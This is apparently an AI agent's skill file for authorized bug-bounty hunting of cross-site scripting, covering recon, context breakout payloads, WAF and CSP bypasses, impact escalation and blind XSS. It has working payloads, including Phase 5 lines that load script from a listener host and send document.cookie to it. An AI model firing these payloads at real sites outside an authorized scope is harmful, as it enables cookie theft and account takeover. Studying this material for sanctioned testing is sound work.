---
name: web-xss-hunting
description: Use when hunting Cross-Site Scripting (XSS) on a web target for a bug bounty or authorized pentest — Bugcrowd/HackerOne. Covers reflected, stored, DOM-based, and blind XSS: recon for injectable params, per-context breakouts, filter/WAF & CSP bypass, impact escalation to account takeover, headless execution proof via the rig, and a VRT-rated report. Plugs into the ~/bugcrowd/rig evidence hub (scope-gate in, evidence bundle out).
---

# Web XSS hunting (jacob) — a spoke on the ~/bugcrowd/rig

XSS = get the app to return attacker-controlled markup/JS that executes in a *victim's* browser, in the victim's authenticated origin — then prove real impact. This skill is the repeatable method, gated by the rig: **scope-gate before any active step, evidence bundle before any finding.**

> **Reality check first:** pure XSS is the most-automated, most-duped, mostly-low-P class. Your edge is (1) breadth of injection points, (2) *verified* impact escalation (P3→P2), and (3) never submitting an unreproduced/`self`-only bug. Restraint = reputation.

---

## Phase 0 — Preconditions (ENTRY gate, hard)

1. Confirm the asset is in scope. For a **live** target you MUST get a green gate before any request:
   ```sh
   python3 ~/bugcrowd/rig/scope-gate/scope.py <url> --scope targets/<name>/scope.txt --oos targets/<name>/oos.txt
   ```
   Proceed only on `scope confirmed:` / `GREEN`. `RED` = stop. Practice labs (`~/bugcrowd/practice/*`, PortSwigger Academy, localhost) are auto-green — test freely.
2. Read the program RoE: rate limits, required test accounts, prohibited techniques, traffic-ID header. Honor them.
3. **Actor split** — `[Claude]` recon, curl probing, static JS review, payload building, headless verify, reporting. `[You]` interactive authenticated Burp/DOM-Invader session + hold the external blind-XSS listener. `[claude-in-chrome MCP]` can now drive a real authed Chrome tab for stateful flows.

---

## Phase 1 — Find injection points (recon)

**Reflected candidates at scale** (verify each tool's flags with `--help` first — they drift; see `references/method-reference.md` for CONFIRMED current syntax):
```sh
gau <target> | gf xss | uro > cand.txt            # historical param URLs, XSS-suspect, deduped
cat cand.txt | Gxss -c 40 -p canary               # which params reflect
cat cand.txt | kxss                               # which special chars survive UNencoded  <-- best signal
arjun -u "https://<target>/path"                  # brute hidden params
```
`kxss` output like `Unfiltered: [" ' < > ( )]` tells you a breakout is viable before you send one payload.

> **At RUNNING these raw tools (`gau`/`Gxss`/`kxss`/`arjun`/`curl`) are phase-denied — the only door is `hunt_probe`.** Get the same recon from the oracle: supply your canary as `expect_marker` and `hunt_probe` returns a `signal` block with `reflected_context` (none/html/attr/js/url — where the canary landed), which of `< > " '` survived literally next to it (the `kxss` tell), and `status_class` (a `4xx` is the WAF/edge block, so you stop payload-grinding a walled host). A non-executing probe is no longer an ambiguous FAIL — the signal distinguishes *not reflected* from *reflected-but-encoded* from *WAF-blocked*. Do param/endpoint discovery (`gau`/`arjun`) while still ARMED (offline), before `/begin`.

**Injection points beyond query params — always try:** POST bodies, JSON fields, path segments, `Referer` / `User-Agent` / `X-Forwarded-*` / `Origin` headers, cookies, uploaded filenames, and any field later shown in an admin/log view (→ blind, Phase 5).

**Stored:** submit a unique canary into every persistence sink (comments, profile, ticket, order note), then confirm it renders in a *later* response / *other* user's view.

**DOM:** pull the JS, grep for sinks; trace source→sink. See `references/dom-xss-deep.md` (owns the full DOM source/sink catalog, DOM Invader, clobbering, gadgets, prototype-pollution, mXSS, Trusted Types).
```sh
grep -REn "innerHTML|outerHTML|document\.write|insertAdjacentHTML|eval\(|new Function|setTimeout\(|\.html\(|location\.(hash|search|href)|postMessage|addEventListener\(.message" ./js/
```

---

## Phase 2 — Identify context, then break out

Reflect a bare canary (`zqxk9`), find where it lands, and **probe which of `< > " ' \` = ( ) ; { }` survive**. (At RUNNING, `hunt_probe`'s `reflected_context` names the landing context and the signal lists the specials that survived — see Phase 1.) Context dictates the payload (full table + tags/handlers in `references/method-reference.md`):

| Context | Minimal breakout |
|---|---|
| Between tags | `<svg onload=alert(document.domain)>` (or `<img src=x onerror=...>`; `<script>` if unfiltered) |
| HTML attribute | `"><svg onload=alert(document.domain)>` · no `>`? `" autofocus onfocus=alert(1) x="` |
| JS string | `'-alert(document.domain)-'` · quote escaped? `\';alert(document.domain)//` |
| Template literal | `${alert(document.domain)}` |
| Event handler attr | HTML-encode the quote: `&apos;-alert(document.domain)-&apos;` |
| href / URL | `javascript:alert(document.domain)` (needs a click) |

Decision: raw specials survive → use the breakout above. Encoded (`&lt;`) → try another reflection/context, or go to Phase 3. Prefer **zero-interaction** auto-firing payloads (`svg onload`, `img onerror`, `body onload`, `details ontoggle`, animation events).

---

## Phase 3 — Evasion when filtered (decision ladder)

Move down the ladder only as far as needed (full set + the 0xsobky polyglot in `references/method-reference.md`):
1. **Case-mangle / alternate sink:** `<svg OnLoad=confirm(document.domain)>` (beats a naive `script`/`onerror`/`alert` blocklist — **lab-verified**).
2. **Alternate tag/handler:** custom tags, `svg`/`video`/`audio`/`details`, animation events.
3. **HTML-entity / URL / unicode encode** the blocked chars (browser decodes in-context).
4. **No-parens / no-quotes:** `onerror=alert;throw 1`, backtick calls, `String.fromCharCode`.
5. **Polyglot** for unknown/multiple reflection points.
Always **reproduce the bypass in a browser** — many WAF "bypasses" reflect but don't execute.

**CSP present?** Read the header first (`curl -sD - <url> -o /dev/null | grep -i content-security-policy`). `script-src 'self'` blocks inline handlers but a same-origin **JSONP** endpoint bypasses it (`"><script src="/jsonp?callback=alert(document.domain)"></script>` — **lab-verified**). Bypass classes (JSONP, whitelist open-redirect, `strict-dynamic` gadget, weak nonce, missing `object-src`/`base-uri`, dangling-markup exfil) in `references/method-reference.md`.

---

## Phase 4 — Escalate to real impact (this is the bounty)

`alert(document.domain)` only proves execution. For the report, demonstrate impact against **your own test account** with a benign marker (see `references/method-reference.md`):
- **HttpOnly set?** (usual) → don't claim cookie theft; pivot to **same-origin request forgery**: read the state-change form, extract its CSRF token from the response, POST an email/password change → **account takeover** (XSS gives two-way same-origin access, so CSRF tokens don't save the defender).
- **HttpOnly absent** → session-cookie exfil to your listener.
- Password-manager autofill capture where applicable.
Keep it non-destructive: your data only, no persistence, honor rate limits.

---

## Phase 5 — Blind XSS (stored, fires in a viewer you never see)

Seed a **call-home** payload, one uniquely-tagged per field, into anything a human later reads (support tickets, signup name, `User-Agent`, order notes). You hold the listener (Collaborator/xss-hunter); I embed it. When it fires in an admin console = low-priv → admin = **P2**. Local practice listener: `~/bugcrowd/rig/verify/listener.js`. Details in `references/method-reference.md` (§6 blind) + `references/dom-xss-deep.md`.
```
"><script src="//COLLAB-ID.oastify.com"></script>
<img src=x onerror="new Image().src='//COLLAB/tag?c='+document.cookie">
```

---

## Phase 6 — Prove it (EXIT gate) → evidence bundle

No finding exists until the rig reproduces it. Terminal step for any candidate:
```sh
python3 ~/bugcrowd/rig/verify/prove.py "<full-payload-URL>" \
        --name <label> --target <name> --expect <expected-domain> \
        [--hash '<fragment>'] [--scope targets/<name>/scope.txt --oos targets/<name>/oos.txt]
```
It runs the scope-gate again, drives headless Chromium, and writes `targets/<name>/evidence/<label>-<ts>/` (`verdict.json` + `screenshot.png` + `summary.md`). `PASS` = executed + expected signal. For blind/dangling, proof = a listener hit, not a dialog.
- `[You]`/`claude-in-chrome` reproduce anything that needs an authenticated session or a click, and attach the screenshot.

---

## Phase 7 — Report (VRT-rated)

One class per report, impact-first, exact repro, root cause + fix. Priorities (full table + template in `references/method-reference.md`):
- Stored → anyone: **P2** · Reflected/DOM (non-self): **P3** · Blind → admin: **P2** · Referer/off-domain: **P4** · **self: P5 / usually N/A**.
Include the evidence bundle (screenshot + verdict) and the victim's privilege (sets the priority).

---

## Pitfalls (don't burn reputation)
- Reflection ≠ execution; HTML-encoded or `textContent` landing = safe, not a bug.
- **self-XSS with no delivery = P5/N/A** — need stored/URL-param/login-CSRF delivery to another user.
- Scanner "XSS" hits: always reproduce with `prove.py` before reporting.
- `<script>` via `innerHTML`/DOM doesn't run — use event markup.
- **`img onerror` needs the `src` to actually error** — an injected path that resolves to a *valid* image never fires `onerror` (xss-game L3-verified). Point `src` at an invalid/404 path (`src=x`, `cloudZ`).
- Dangling-markup `<img src>` token exfil is **dead in modern Chrome** (lab-verified) — pivot sinks.
- `alert()` blocked cross-origin in modern Chrome → use `print()`/`confirm()`/`document.title`.
- Tool flags drift (dalfox v3 changed its CLI) — `--help` before trusting any command.

## References
- `references/method-reference.md` — the full method: context breakouts, tags/handlers, evasion ladder + polyglot, impact escalation, blind XSS, CSP block/bypass, dangling markup, **VRT priority table**, recon pipeline (CONFIRMED current syntax), report template, and §12 empirical results.
- `references/dom-xss-deep.md` — DOM-based XSS deep dive: source/sink catalogs, taint flow, DOM Invader, clobbering, script gadgets, prototype-pollution→XSS, mXSS/DOMPurify, Trusted Types.
- `references/lab-evidence.md` — the local-lab correlation run (proof each class fires + the two corrections).
- `eval/` — known-vulnerable cases the rig scores this skill against (catches rot).
